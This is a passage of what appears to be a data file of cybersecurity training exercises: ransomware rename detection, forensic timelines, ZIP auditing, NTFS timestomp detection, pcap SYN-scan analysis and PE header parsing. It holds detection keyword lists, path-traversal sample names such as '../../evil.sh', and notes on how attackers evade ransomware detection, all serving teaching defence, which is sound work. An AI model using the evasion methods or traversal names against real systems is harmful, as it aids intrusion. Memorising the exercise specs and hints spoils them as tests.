        'Decoding as UTF-8 or ASCII: you get the right letters with a null byte between each, and string searches for "iex" fail. -EncodedCommand is always UTF-16LE.',
        'Searching only for "-enc": -e, -ec, -EncodedC and /enc are all accepted, and so are Unicode dashes.',
        'Alerting on the switch alone: Red Canary warns that many management tools use encoded commands legitimately, so decode and judge the content instead.',
      ],
    },
    industry: {
      incidents: [],
      tools: ['CyberChef (From Base64, Decode text UTF-16LE)', 'PowerShell Script Block Logging (event 4104)', 'Sysmon event 1 and Windows event 4688 (process command lines)', 'Splunk and Elastic prebuilt PowerShell detections'],
      refs: [
        { label: 'Microsoft Learn: about_PowerShell_exe (-EncodedCommand is base64 of UTF-16LE)', url: 'https://learn.microsoft.com/en-ca/powershell/module/microsoft.powershell.core/about/about_powershell_exe?view=powershell-5.1' },
        { label: 'Microsoft Learn: about_Pwsh (aliases -e, -ec, -ep, -w)', url: 'https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_pwsh' },
        { label: 'Red Canary Threat Detection Report: PowerShell', url: 'https://redcanary.com/threat-detection-report/techniques/powershell/' },
        { label: 'Splunk Security Content: Malicious PowerShell Process - Encoded Command', url: 'https://research.splunk.com/endpoint/c4db14d9-7909-48b4-a054-aa14d89dbb19' },
      ],
    },
    editorial: [
      'One regex finds the switch in all its spellings and captures the argument; a tolerant base64 step restores padding and rejects junk; a strict UTF-16LE decode rejects odd lengths. Peeling layers is a bounded loop that prefers another encoded switch and falls back to a FromBase64String blob, choosing the text encoding from what the layer itself says. Indicators are just named regexes run over the original line and every layer.',
      'Each layer costs O(length) to search and decode, and layers shrink, so a command line of length n costs O(n x depth) at worst with O(n) memory. The max_depth bound matters: a hostile sample could otherwise nest hundreds of layers to stall an automated pipeline.',
    ],
    terms: ['malware', 'ioc', 'regex', 'incident-response'],
  },
  {
    slug: 'cyber-ransomware-renames',
    title: 'Detect ransomware by mass file renames',
    domain: 'cyber',
    side: 'defence',
    kind: 'code',
    track: 'Detection & logs',
    level: 'Medium',
    points: 200,
    minutes: 35,
    attack: { label: 'T1486 Data Encrypted for Impact', url: 'https://attack.mitre.org/techniques/T1486/' },
    live: true,
    summary: 'From file-system events, alert on a process that renames many files to one new extension inside a sliding window, ignore normal saves and log rotation, and count its ransom-note folders.',
    lesson: [
      'In November 2022 AIIMS New Delhi, one of India\'s best-known hospitals, reported an IT outage from a suspected ransomware attack; its e-hospital servers went down and staff switched to manual operations. Ransomware does to files what a padlock does to a cupboard: the data is still there, but nobody can use it.',
      'Most ransomware encrypts a file and then renames it with its own extension: MITRE lists Ryuk adding .RYK, BitPaymer .locked and Medusa .medusa, along with a ransom note such as !READ_ME_MEDUSA!!!.txt in many folders. A normal user never renames hundreds of files to one brand-new extension in a minute. That burst is something an endpoint agent can see before the whole share is gone.',
      'The hard part is not counting, it is not crying wolf. Word renames temporary files on every save, logrotate renames app.log to app.log.1 every night and browsers rename finished downloads. You will write a sliding-window detector that ignores those patterns and reports the process, the extension and how widely it dropped notes.',
    ],
    hood: {
      text: [
        'File-system monitoring (Sysmon, EDR minifilter drivers, Linux fanotify or auditd) produces events with a time, the process, the operation and the paths. A rename event has an old and a new path, and the extension is the part after the last dot of the file name, lower-cased so .RYK and .ryk are the same.',
        'A sliding window keeps, for each (pid, new extension), a deque of rename times; append the new time and pop from the left while the oldest is more than window seconds old. When the deque reaches threshold, that process has renamed threshold files to one extension within the window. Each event is pushed and popped at most once, so this is O(1) amortised per event.',
        'MITRE\'s detection notes for T1486 describe high-frequency file writes with uncommon extensions followed by ransom note creation. Combining the two signals is stronger than either: many folders with a new readme-style note from the same process is hard to explain innocently.',
      ],
    },
    task: {
      statement: [
        'Write detect_ransomware(events, window=60, threshold=20, allow=("tmp", "bak", "part", "crdownload")). Each event is a dict with time, pid, process, op ("create", "write", "rename" or "delete"), path and, for renames, new_path.',
        'Return (pid, process, alert_time, extension, note_folders) for each pid that alerts, sorted by alert_time then pid. alert_time is the time of the rename that first brought threshold counted renames to one extension within window seconds (inclusive).',
      ],
      example:
        '25 renames by pid 4410 at t=100..124: notes{i}.DOCX -> notes{i}.DOCX.RYK, plus RyukReadMe.txt created\n\ndetect_ransomware(events)  ->  [(4410, "invoice_viewer.exe", 119, "ryk", 1)]',
      rules: [
        'Paths may use \\ or / and any case. The extension is the lower-cased text after the last dot of the file name ("" if none, or if the name is only a dot-file).',
        'A rename counts if the new extension is not empty, differs from the old one, is not in allow and is not all digits.',
        'Ransom notes: create or write of a file whose lower-case name contains readme, read_me, decrypt, restore, recover or how_to and ends in .txt, .html or .hta. note_folders counts distinct folders for that pid, at any time.',
        'Events may arrive out of order: process them by time (ties by input order). Standard library only.',
      ],
    },
    hints: [
      'Normalise a path with p.replace("\\\\", "/").lower(), then rpartition("/") for the folder and name, and rpartition(".") for the extension.',
      'Keep recent = {(pid, ext): deque()} and pop while q[0] < t - window; once a pid has alerted you can skip its later renames.',
      'Collect notes in a dict pid -> set(folders) during the same pass, and build the result tuples at the end.',
    ],
    flip: {
      title: 'How attackers get around this',
      points: [
        'Slow encryption: a few files a minute stays under any rate threshold. Longer windows and canary files (decoys that should never change) catch the slow ones.',
        'No rename: some ransomware overwrites files in place or writes encrypted copies with random names, so defenders also watch entropy of written data and mass deletes.',
        'Encrypting from another machine over SMB: the local agent on the file server sees the renames under the server process, so central file-server auditing matters as much as endpoint agents.',
      ],
    },
    industry: {
      incidents: [
        {
          name: 'AIIMS New Delhi ransomware outage',
          year: '2022',
          text: 'On 23 November 2022 AIIMS New Delhi reported an IT outage due to a suspected ransomware attack; its e-hospital servers went down and the hospital switched to manual operations.',
          url: 'https://www.healthcareitnews.com/news/asia/aiims-delhi-turns-manual-following-ransomware-attack',
        },
      ],
      tools: ['Sysmon (FileCreate and related events)', 'Microsoft Defender for Endpoint controlled folder access', 'Wazuh FIM', 'EDR canary or decoy files'],
      refs: [
        { label: 'MITRE ATT&CK T1486 Data Encrypted for Impact', url: 'https://attack.mitre.org/techniques/T1486/' },
        { label: 'Healthcare IT News: AIIMS Delhi turns manual following ransomware attack', url: 'https://www.healthcareitnews.com/news/asia/aiims-delhi-turns-manual-following-ransomware-attack' },
        { label: 'Al Jazeera: Cyberattack on top Indian hospital highlights security risk', url: 'https://www.aljazeera.com/economy/2022/12/7/cyberattack-on-top-indian-hospital-highlights-security-risk' },
      ],
    },
    editorial: [
      'Sort the events by time, then sweep once. Note-like creates go into a per-pid set of folders. Each counted rename (new, different, not allowed, not numeric extension) is appended to the deque for (pid, extension); old times fall off the left; the first time the deque reaches threshold, record the alert for that pid and stop counting it.',
      'Sorting costs O(n log n); the sweep is O(n) amortised, since every time enters and leaves a deque once, and memory is O(events inside the windows + folders). On an endpoint the same logic runs in streaming form, so the alert can trigger isolation while most files are still intact.',
    ],
    terms: ['malware', 'sliding-window', 'incident-response', 'hash-map'],
  },
  {
    slug: 'cyber-super-timeline',
    title: 'Build a timeline from mixed evidence',
    domain: 'cyber',
    side: 'forensics',
    kind: 'code',
    track: 'Forensics',
    level: 'Medium',
    points: 200,
    minutes: 35,
    live: true,
    summary: 'Merge a Sleuth Kit body file, timestamped bash history and an auth log with no year into one UTC timeline with macb flags, then cut it to the minutes that matter.',
    lesson: [
      'A startup in Kochi finds a web shell on its staging server. The founders want to know what happened and in what order before they talk to their customers. You have three pieces of evidence: a file-system listing from the disk image, the deploy user\'s bash history and /var/log/auth.log.',
      'Each piece tells part of the story with its own clock. The file listing has four times per file, in Unix seconds. Bash history only has times if HISTTIMEFORMAT was set, written as #<epoch> comment lines. The auth log has local time with no year. Read separately, they are three lists; merged on one clock, they become "the attacker logged in at 10:00, downloaded k.sh at 10:02, made it executable and ran it with sudo".',
      'Forensic analysts call this a super timeline, and tools such as Plaso (log2timeline) build them from hundreds of sources. You will build a small one by hand, which is the best way to understand what those tools are doing and where they can go wrong.',
    ],
    hood: {
      text: [
        'The Sleuth Kit body file (TSK 3.x) has eleven pipe-separated fields: MD5|name|inode|mode_as_string|UID|GID|size|atime|mtime|ctime|crtime. The mactime tool turns it into a timeline, writing one row per distinct time with flags in the order m (modified), a (accessed), c (metadata changed) and b (born), using a dot for letters that do not apply, so "m.cb" means modified, changed and created at the same second.',
        'File names can contain a pipe, so splitting from the left breaks. The first field is always MD5 and the last nine are fixed, so the name is everything in between. A time of 0 means "not recorded" and must not become an event in 1970.',
        'Bash writes timestamps into the history file as the history comment character followed by digits (#1772686960) when HISTTIMEFORMAT is set, and on reading, such a line marks the time of the entry after it and the boundary of multi-line entries. Commands before the first timestamp have no time, and guessing one is worse than leaving them out.',
      ],
    },
    task: {
      statement: [
        'Write build_timeline(bodyfile="", history="", authlog="", year=2026, tz_minutes=330, start=None, end=None). Each argument is the text of one evidence file.',
        'Return a list of (utc_iso, source, description) with utc_iso as "YYYY-MM-DDTHH:MM:SSZ", source "fs", "bash" or "auth", sorted by time, then source, then description, keeping only events with start <= epoch <= end when those are given.',
      ],
      example:
        'bodyfile: 0|/var/www/html/up.php|1201|r/rrw-r--r--|33|33|512|<T+50>|<T+10>|<T+10>|<T+10>\n->  ("2026-03-05T04:30:10Z", "fs", "m.cb /var/www/html/up.php")\n    ("2026-03-05T04:30:50Z", "fs", ".a.. /var/www/html/up.php")',
      rules: [
        'Body file: one "fs" event per distinct non-zero time, described as "<macb flags> <name>". Skip lines with fewer than 11 fields or non-numeric times.',
        'History: one "bash" event per entry after a #<digits> line, with the entry\'s non-blank lines joined by "\\n". Skip lines before the first timestamp.',
        'Auth log: syslog lines "Mmm dd hh:mm:ss host message" in local time tz_minutes ahead of UTC; the description is the message after the host. Add a year when the month goes backwards. Skip other lines.',
        'Standard library only (datetime, re).',
      ],
    },
    hints: [
      'For the body file: parts = line.split("|"); name = "|".join(parts[1:-9]); atime, mtime, ctime, crtime = map(int, parts[-4:]).',
      'Group the four times in a dict time -> set of letters, then flags = "".join(c if c in letters else "." for c in "macb").',
      'Collect (epoch, source, description) tuples from all three, filter by start and end, sort the tuples and only format the time at the end.',
    ],
    flip: {
      title: 'Common mistakes',
      points: [
        'Mixing clocks: auth.log in IST next to epoch times in UTC puts the login five and a half hours away from the files it touched.',
        'Trusting file times blindly: atime may not be updated (noatime or relatime mounts) and times can be changed by tools such as touch, so treat the timeline as evidence to cross-check, not proof.',
        'Dropping duplicates: four separate events for one second hide the useful fact that a file was created and modified together; merge them into macb flags instead.',
      ],
    },
    industry: {
      incidents: [],
      tools: ['Plaso / log2timeline and psort', 'The Sleuth Kit (fls, mactime)', 'Timesketch', 'Eric Zimmerman\'s Timeline Explorer'],
      refs: [
        { label: 'Plaso documentation (super timelines)', url: 'https://plaso.readthedocs.io/' },
        { label: 'Forensics Wiki: body file (TSK 3.x field order)', url: 'https://forensics.wiki/body_file' },
        { label: 'GNU Bash manual: Bash History Facilities (timestamps in the history file)', url: 'https://www.gnu.org/s/bash/manual/html_node/Bash-History-Facilities.html' },
        { label: 'RFC 3164: The BSD syslog Protocol (timestamp format)', url: 'https://www.rfc-editor.org/rfc/rfc3164.txt' },
      ],
    },
    editorial: [
      'Write three small parsers that all emit (epoch, source, description), keep times as integers until the very end, filter, sort the tuples, then format. The body file parser is the tricky one: take the name from the middle so pipes survive, skip zero times, and merge equal times into one macb row. The history parser is a little state machine that flushes an entry whenever a new timestamp line appears or the file ends.',
      'Parsing is O(total lines) and the sort is O(E log E) for E events, with O(E) memory. Plaso works the same way at a far larger scale: per-source parsers produce events into a storage file and psort sorts and filters them for output.',
    ],
    terms: ['digital-forensics', 'log', 'linux-shell', 'sorting'],
  },
  {
    slug: 'cyber-zip-central-dir',
    title: 'Read a ZIP central directory by hand',
    domain: 'cyber',
    side: 'forensics',
    kind: 'code',
    track: 'Forensics',
    level: 'Hard',
    points: 300,
    minutes: 55,
    live: true,
    summary: 'Find the end-of-central-directory record behind a comment, read every 46-byte central header with struct, then audit the archive for Zip Slip names, duplicates, local/central mismatches and zip bombs.',
    lesson: [
      'A student portal at a Pune college lets students upload project submissions as .zip files, and the server unzips them into a folder for the examiners. One upload contains a file called ../../.bashrc. Another is 40 KB and expands to 3 GB. The developer who built the portal asks you to write a checker that runs before anything is extracted.',
      'ZIP keeps its table of contents at the end of the file, in the central directory, so a reader can list an archive without reading the data. That design also creates room for tricks: the central directory and the per-file local headers can disagree, names can climb out of the target folder, and two entries can share a name.',
      'In 2018 Snyk disclosed Zip Slip, a family of archive-extraction bugs in many libraries where names like ../../evil.sh were written outside the target folder. In 2013 the Android "Master Key" bug let an attacker put two entries with the same name in an APK, so the signature check read one and the installer used the other. You will read the format by hand and check for both.',
    ],
    hood: {
      text: [
        'PKWARE\'s APPNOTE defines the records. The end of central directory record starts with signature 0x06054b50 ("PK\\x05\\x06" on disk, little-endian), then disk numbers, the entry count, the central directory size and offset, and a 2-byte comment length followed by the comment. Because the comment can be up to 65,535 bytes, the record has to be found by searching backwards, and a real one\'s comment length must reach exactly to the end of the file.',
        'Each central directory header starts with 0x02014b50 and is 46 fixed bytes: version made by, version needed, flags, method, MS-DOS time and date, CRC-32, compressed size, uncompressed size, name, extra and comment lengths, disk number, internal and external attributes and the offset of the local header, then the variable fields. Flag bit 0 means encrypted and bit 11 means the name is UTF-8; otherwise it is the old IBM code page 437.',
        'MS-DOS dates pack the year minus 1980 in bits 9-15, the month in 5-8 and the day in 0-4; times pack hours in 11-15, minutes in 5-10 and seconds divided by 2 in 0-4. Every local header starts with 0x04034b50 and repeats the name, which is what you compare to catch a central/local mismatch. (ZIP64 extensions for very large archives are left out of this practice.)',
      ],
    },
    task: {
      statement: [
        'Write read_central_directory(data) -> list of entry dicts with name, method, compressed, size, crc, offset, encrypted and modified ("YYYY-MM-DD HH:MM:SS"), in central directory order. Raise ValueError if there is no valid end record.',
        'Write audit_zip(data, max_ratio=100, min_size=1 << 20) -> sorted list of findings "traversal:<name>", "duplicate:<name>", "mismatch:<name>" and "bomb:<name>".',
      ],
      example:
        'data = a zip with "assignments/dsa.py" and comment b"submitted by roll no 21CS042"\n\nread_central_directory(data)[0]  ->  {"name": "assignments/dsa.py", "method": 0, "compressed": 480, "size": 480,\n                                    "crc": ..., "offset": 0, "encrypted": False, "modified": "2026-03-05 10:30:14"}',
      rules: [
        'Search backwards from len - 22 (at most 65,535 + 22 bytes) for "PK\\x05\\x06" whose comment length ends exactly at the end of the file.',
        'Names: UTF-8 when flag bit 11 is set, else cp437. Use struct with little-endian formats ("<HHHHHHIIIHHHHHII" fits the 42 bytes after the signature).',
        'traversal: name starts with / or has a drive letter ("C:") or any ".." part, splitting on / and \\. duplicate: a later entry with the same name ignoring case and \\ vs /. mismatch: the local header at offset is missing, lacks "PK\\x03\\x04" or has different name bytes. bomb: size >= min_size and size / compressed > max_ratio.',
        'Standard library only (struct). Never extract anything.',
      ],
    },
    hints: [
      'pos = len(data) - 22; walk pos down while data[pos:pos+4] != b"PK\\x05\\x06" or the comment length at pos + 20 does not satisfy pos + 22 + n == len(data).',
      'struct.unpack_from("<HHHHIIH", data, eocd + 4) gives (disk, cd_disk, entries_here, total, size, offset, comment_len). Then loop total times, advancing by 46 + name + extra + comment lengths.',
      'For the audit keep the raw name bytes from the central header and compare them with data[off + 30 : off + 30 + local_name_len], where the local name length is at off + 26.',
    ],
    flip: {
      title: 'Common mistakes',
      points: [
        'Assuming the end record is the last 22 bytes: any archive comment breaks that, and a comment can even contain a fake signature.',
        'Trusting one side: tools that read local headers and tools that read the central directory can see different files in the same archive. Check that they agree.',
        'Checking only "../" with forward slashes: Windows extractors also accept backslashes and drive-relative names such as C:evil.bat.',
      ],
    },
    industry: {
      incidents: [
        {
          name: 'Zip Slip',
          year: '2018',
          text: 'Snyk publicly disclosed Zip Slip on 5 June 2018: crafted archive entry names such as ../../evil.sh made many extraction libraries write outside the target folder.',
          url: 'https://security.snyk.io/research/zip-slip-vulnerability',
        },
        {
          name: 'Android "Master Key" bug',
          year: '2013',
          text: 'Reported by Bluebox Security: Android accepted APKs with two entries of the same name; signature verification used one entry and the installed app used the other.',
          url: 'https://lwn.net/Articles/558257/',
        },
      ],
      tools: ['Python zipfile', 'zipinfo / unzip -Z', '7-Zip', 'binwalk and hex editors'],
      refs: [
        { label: 'PKWARE APPNOTE.TXT: .ZIP File Format Specification', url: 'https://pkware.cachefly.net/webdocs/casestudies/APPNOTE.TXT' },
        { label: 'Microsoft Learn: DosDateTimeToFileTime (MS-DOS date and time bits)', url: 'https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-dosdatetimetofiletime' },
        { label: 'Snyk: Zip Slip vulnerability', url: 'https://security.snyk.io/research/zip-slip-vulnerability' },
        { label: 'LWN: Android\'s "master key" bug (2013)', url: 'https://lwn.net/Articles/558257/' },
      ],
    },
    editorial: [
      'Locate, then walk. A bounded backward search finds the one end record whose comment length is consistent with the file size; its offset and count drive a loop over 46-byte central headers decoded with a single struct format, advancing past the three variable fields each time. The audit reuses the same walk, keeps the raw name bytes, and checks each entry: name safety, a case-insensitive seen-set for duplicates, the local header\'s signature and name, and the size ratio.',
      'Finding the end record is O(min(n, 65,557)); the walk is O(entries + total name bytes); memory is O(entries). Nothing is decompressed, which is the point: a checker that inflates data to judge it can itself be knocked over by the bomb it is looking for.',
    ],
    terms: ['digital-forensics', 'file-carving', 'malware', 'hash-set'],
  },
  {
    slug: 'cyber-timestomp-detect',
    title: 'Catch timestomping in NTFS timestamps',
    domain: 'cyber',
    side: 'forensics',
    kind: 'code',
    track: 'Forensics',
    level: 'Hard',
    points: 300,
    minutes: 45,
    attack: { label: 'T1070.006 Indicator Removal: Timestomp', url: 'https://attack.mitre.org/techniques/T1070/006/' },
    live: true,
    summary: 'Convert FILETIME values with 100 ns precision, compare $STANDARD_INFORMATION with $FILE_NAME, and flag files whose times run backwards, have zeroed fractions, lie in the future or predate the volume.',
    lesson: [
      'An IIS web server at a Gurugram e-commerce firm has a file called shell.aspx in a folder full of ASP.NET files from 2019. Explorer says it was created in 2019 too, exactly like its neighbours. The attacker wanted it to blend in, and on the surface it does.',
      'Changing a file\'s visible times is called timestomping. MITRE notes that on Windows the $STANDARD_INFORMATION ($SI) attribute is the one usually changed, because ordinary user-level API calls can set it, while the $FILE_NAME ($FN) attribute in the same MFT record is maintained by the kernel and is hard to change without moving or renaming the file. MITRE\'s examples include APT29 changing the $SI times of web shells to match other files in the folder.',
      'So the trick leaves a seam. If $SI says the file was created years before $FN says it was, or if the $SI times are whole seconds while real NTFS times carry 100-nanosecond fractions, someone has edited them. You will write the checks a forensic analyst runs over an MFT export.',
    ],
    hood: {
      text: [
        'NTFS stores each time as a FILETIME: a 64-bit count of 100-nanosecond intervals since 1 January 1601 UTC. That means seven decimal digits of fraction; 116444736000000000 is the Unix epoch, 1970-01-01. Comparing whole seconds throws away exactly the detail that timestomping often breaks.',
        'Each MFT record has $STANDARD_INFORMATION (attribute type 0x10) and one or more $FILE_NAME attributes (0x30), each with created, modified, MFT-modified and accessed times. Tools such as Eric Zimmerman\'s MFTECmd show both; Kroll\'s write-up describes its SI<FN flag (created in 0x10 earlier than in 0x30) and its "uSecZeros" flag for zeroed sub-seconds, and warns that zeroed sub-seconds alone are only a potential indicator because some application files have them legitimately.',
        'Two cheap sanity checks add to that: no time can be after the moment the evidence was collected, and nothing on the volume can have been created before the volume itself was formatted. Attackers who copy times from a system file often pick dates older than the disk.',
      ],
    },
    task: {
      statement: [
        'Write filetime_to_iso(ft) -> "YYYY-MM-DDTHH:MM:SS.fffffffZ" (seven digits) and find_timestomps(records, volume_created, now).',
        'records are dicts {"path", "si": {...}, "fn": {...} or None}, each time dict with created, modified, mft_modified and accessed as FILETIME integers. Return (path, filetime_to_iso(si created), sorted_reasons) for records with at least one reason, sorted by path.',
      ],
      example:
        'shell.aspx  si.created = 2019-03-18 21:12:44.711   fn.created = 2026-03-05 02:14:09.5504321\nvolume formatted 2024-06-01\n\nfind_timestomps(records, VOL, NOW)  ->\n  [("C:\\\\inetpub\\\\wwwroot\\\\aspnet_client\\\\shell.aspx", "2019-03-18T21:12:44.7110000Z", ["before-volume", "si-before-fn"])]',
      rules: [
        'si-before-fn: si created < fn created (full integers). zero-subsec: si created and si modified are both whole seconds (value % 10,000,000 == 0) and fn created is not. These two need fn; skip them when fn is None.',
        'future: any of the four $SI times > now. before-volume: si created < volume_created.',
        'Standard library only (datetime). datetime(1601, 1, 1) + timedelta(seconds=...) works; keep the fraction as an integer.',
      ],
    },
    hints: [
      'secs, frac = divmod(ft, 10_000_000); the date is datetime(1601, 1, 1) + timedelta(seconds=secs) and the fraction prints as "%07d" % frac.',
      'Never convert to float seconds: 2026 in FILETIME is about 1.3e17, beyond what a float holds to 100 ns.',
      'Build a set of reasons per record, only touching fn when it is not None, and append the tuple when the set is non-empty; sort the list at the end.',
    ],
    flip: {
      title: 'Common mistakes',
      points: [
        'Rounding to seconds or milliseconds before comparing, which hides a one-tick difference and every zeroed fraction.',
        'Treating every SI-before-FN as malicious: copying or extracting a file can preserve an older modified time, so read the other fields and the file\'s story before calling it.',
        'Forgetting double timestomping: MITRE notes adversaries may change $FN too, for example by moving the file after stomping $SI, so add the USN journal and $LogFile to the timeline when the stakes are high.',
      ],
    },
    industry: {
      incidents: [],
      tools: ['MFTECmd and Timeline Explorer', 'KAPE', 'analyzeMFT', 'The Sleuth Kit (istat)'],
      refs: [
        { label: 'MITRE ATT&CK T1070.006 Indicator Removal: Timestomp', url: 'https://attack.mitre.org/techniques/T1070/006/' },
        { label: 'Kroll: Detecting and analysing timestomping with KAPE', url: 'https://www.kroll.com/en/publications/cyber/anti-forensic-tactics/detecting-analyzing-timestomping-with-kape' },
        { label: 'SANS: Digital forensics, detecting time stamp manipulation', url: 'https://www.sans.org/blog/digital-forensics-detecting-time-stamp-manipulation/' },
        { label: 'Microsoft Learn [MS-DTYP]: FILETIME', url: 'https://learn.microsoft.com/en-ca/openspecs/windows_protocols/ms-dtyp/2c57429b-fdd4-488f-b5fc-9e4cf020fcdf' },
      ],
    },
    editorial: [
      'Keep every time as an exact integer. filetime_to_iso is a divmod into seconds and ticks plus a timedelta from 1601. The detector is four independent predicates over the integers, two of which need $FN; collecting reasons in a set and sorting both the reasons and the rows makes the output deterministic.',
      'Each record is O(1), so n records cost O(n) plus O(k log k) to sort k findings. Real triage applies the same logic to millions of MFT rows exported by MFTECmd, then an analyst reviews the short list together with the folder\'s other files.',
    ],
    terms: ['digital-forensics', 'chain-of-custody', 'incident-response', 'malware'],
  },
  {
    slug: 'cyber-pcap-reader',
    title: 'Read a pcap file without libraries',
    domain: 'cyber',
    side: 'forensics',
    kind: 'code',
    track: 'Forensics',
    level: 'Hard',
    points: 300,
    minutes: 60,
    attack: { label: 'T1046 Network Service Discovery', url: 'https://attack.mitre.org/techniques/T1046/' },
    live: true,
    summary: 'Parse classic pcap in either byte order with micro- or nanosecond stamps, walk Ethernet, VLAN tags, IPv4 options and fragments, then find SYN scans and the ports that answered.',
    lesson: [
      'The networking lab at an engineering college in Coimbatore keeps a tcpdump running on the uplink. After a complaint from the ISP about a scan coming from campus, the lab in-charge hands you a capture and a challenge: "Wireshark is not installed on the analysis box. Can you read it yourself?"',
      'You can. A pcap file is a 24-byte header followed by records, each a 16-byte header and the bytes of one captured frame. Inside the frame are the protocol headers you studied in the networks course: Ethernet, then IPv4, then TCP or UDP, all at fixed offsets you can read with struct.',
      'Doing it yourself teaches you what tools quietly handle for you: captures written on big-endian machines, nanosecond timestamps, VLAN tags in the Ethernet header, IP options that shift the TCP header, fragments without ports and files cut off mid-packet. Then the parsed packets answer the question: who sent SYNs to a thousand ports, and which ports said yes?',
    ],
    hood: {
      text: [
        'The pcap file header is 24 bytes: magic number, major and minor version, two reserved fields, SnapLen and LinkType. The magic says how to read the rest: 0xA1B2C3D4 means microsecond timestamps and 0xA1B23C4D nanoseconds, and if the bytes appear reversed (D4 C3 B2 A1) the file was written little-endian. The link type is the low 16 bits of the last field; 1 is Ethernet and 101 is raw IP. Each record header holds seconds, the fraction, the captured length and the original length, with no padding between records.',
        'Ethernet puts a 2-byte EtherType at offset 12: 0x0800 is IPv4, and 0x8100 means an 802.1Q VLAN tag sits there with the real type 4 bytes later. IPv4 gives its header length in 32-bit words (IHL, at least 5), the protocol at byte 9 and the addresses at bytes 12 and 16, and a fragment with a non-zero offset carries the middle of a payload, so it has no TCP or UDP header.',
        'In TCP the ports are the first four bytes and the flags byte sits at offset 13: FIN 0x01, SYN 0x02, RST 0x04, PSH 0x08, ACK 0x10. A SYN scan sends SYN without ACK to many ports; an open port replies SYN+ACK (0x12) and a closed one RST+ACK.',
      ],
    },
    task: {
      statement: [
        'Write read_pcap(data) -> list of IPv4 packet dicts {"ts_ns", "src", "dst", "proto", "sport", "dport", "tcp_flags", "length"} in file order, and syn_scan(packets, min_ports=10).',
        'syn_scan returns (src, dst, ports_probed, open_ports) for each (src, dst) where src sent SYN without ACK to at least min_ports distinct ports; open_ports is the sorted list of probed ports where dst answered SYN+ACK. Sort by ports_probed (largest first), then src, then dst.',
      ],
      example:
        'record 1: Ethernet / IPv4 192.0.2.10 -> 198.51.100.5 / TCP 51000 -> 443, flags 0x02, at T s + 250000 us\n\nread_pcap(data)[0]  ->  {"ts_ns": T * 10**9 + 250000000, "src": "192.0.2.10", "dst": "198.51.100.5",\n                        "proto": 6, "sport": 51000, "dport": 443, "tcp_flags": 2, "length": 54}',
      rules: [
        'Support all four magic byte sequences and link types 1 and 101; anything else raises ValueError. length is the original length from the record header.',
        'Skip non-IPv4 frames (ARP, IPv6) and step over one 802.1Q tag. Use IHL to find the transport header.',
        'sport/dport are None for non-TCP/UDP, for fragments with a non-zero offset and when fewer than 4 transport bytes were captured; tcp_flags is None unless 14 TCP bytes are present.',
        'Stop cleanly if the last record is cut off. Standard library only (struct).',
      ],
    },
    hints: [
      'Map data[:4] to (byte-order prefix, fraction scale): {b"\\xa1\\xb2\\xc3\\xd4": (">", 1000), b"\\xd4\\xc3\\xb2\\xa1": ("<", 1000), ...} and build every record-header format from that prefix.',
      'Protocol headers are always big-endian (network order) whatever the file order, so use ">H" for EtherType and ports.',
      'In syn_scan collect probed[(src, dst)] = set of dports for SYN-without-ACK and opened[(dst, src)] = set of sports for SYN+ACK replies, then intersect.',
    ],
    flip: {
      title: 'Common mistakes',
      points: [
        'Assuming the IP header is 20 bytes: with options the TCP ports move, and you read garbage ports and flags.',
        'Reading protocol fields in the file\'s byte order: the pcap headers follow the writer\'s machine, but packet bytes are always network order.',
        'Confusing a busy client with a scanner: thousands of SYNs to one port from new source ports is normal browsing; the scan signal is many distinct destination ports on one host.',
      ],
    },
    industry: {
      incidents: [],
      tools: ['tcpdump and libpcap', 'Wireshark and tshark', 'Zeek (conn.log)', 'Suricata and Snort (scan detection)'],
      refs: [
        { label: 'IETF draft-ietf-opsawg-pcap: PCAP Capture File Format', url: 'https://www.ietf.org/archive/id/draft-ietf-opsawg-pcap-09.html' },
        { label: 'tcpdump.org: Link-layer header types (LINKTYPE_ETHERNET = 1, LINKTYPE_RAW = 101)', url: 'https://www.tcpdump.org/linktypes.html' },
        { label: 'RFC 791: Internet Protocol (IHL, protocol, fragment offset)', url: 'https://www.rfc-editor.org/rfc/rfc791.txt' },
        { label: 'RFC 9293: Transmission Control Protocol (header and control bits)', url: 'https://www.rfc-editor.org/rfc/rfc9293.html' },
      ],
    },
    editorial: [
      'Read the magic once to fix the byte order and the timestamp scale, then loop over records with a single struct format, stopping when a header or its bytes do not fit. Peel layers with explicit bounds checks: Ethernet (and an optional VLAN tag) to IPv4, IHL to the transport header, then ports and flags only when they were captured and the packet is not a later fragment. The scan detector is two dictionaries of sets and an intersection.',
      'Parsing is O(file size) with O(packets) output; syn_scan is O(packets) time and O(distinct (src, dst, port) triples) memory. Zeek does the same decoding in C++ at line rate and writes conn.log, where the scan shows up as one source with many short failed connections.',
    ],
    terms: ['tcp-handshake', 'port', 'digital-forensics', 'ids-ips'],
  },
  {
    slug: 'cyber-pe-header',
    title: 'Parse a Windows PE header',
    domain: 'cyber',
    side: 'forensics',
    kind: 'code',
    track: 'Malware analysis',
    level: 'Hard',
    points: 300,
    minutes: 50,
    attack: { label: 'T1027.002 Software Packing', url: 'https://attack.mitre.org/techniques/T1027/002/' },
    live: true,
    summary: 'Follow e_lfanew from the MZ stub to "PE\\0\\0", decode the COFF and optional headers and the section table, and flag packer signs: W+X sections, odd entry points, truncation and forged timestamps.',
    lesson: [
      'A classmate forwards a "scholarship form" that arrived as form.exe in a WhatsApp group. You will not run it. But before handing it to anyone, you can learn a lot by reading its headers: what CPU it is for, when it claims to have been built, where it starts running and whether its sections look packed.',
      'Every Windows executable and DLL uses the Portable Executable (PE) format. It begins with an old MS-DOS header starting "MZ"; at offset 0x3C that header stores the file offset of the real PE signature, "PE\\0\\0". After the signature come the COFF file header, the optional header and a table of sections such as .text (code) and .data.',
      'Analysts read these headers first because they are cheap and hard to fake perfectly. In 2018 Kaspersky showed that the Olympic Destroyer wiper carried a header copied from a Lazarus sample to frame them, and caught the forgery because the header did not match the rest of the file. You will write a header parser and a set of anomaly checks, working on synthetic headers the tests build.',
    ],
    hood: {
      text: [
        'Microsoft\'s PE specification: at 0x3C the DOS stub holds the offset of the 4-byte signature "PE\\0\\0". The 20-byte COFF header follows with Machine (0x14C I386, 0x8664 AMD64, 0xAA64 ARM64), NumberOfSections, TimeDateStamp (seconds since 1970; 0 or 0xFFFFFFFF are not real dates), PointerToSymbolTable, NumberOfSymbols, SizeOfOptionalHeader and Characteristics (0x0002 executable image, 0x2000 DLL).',
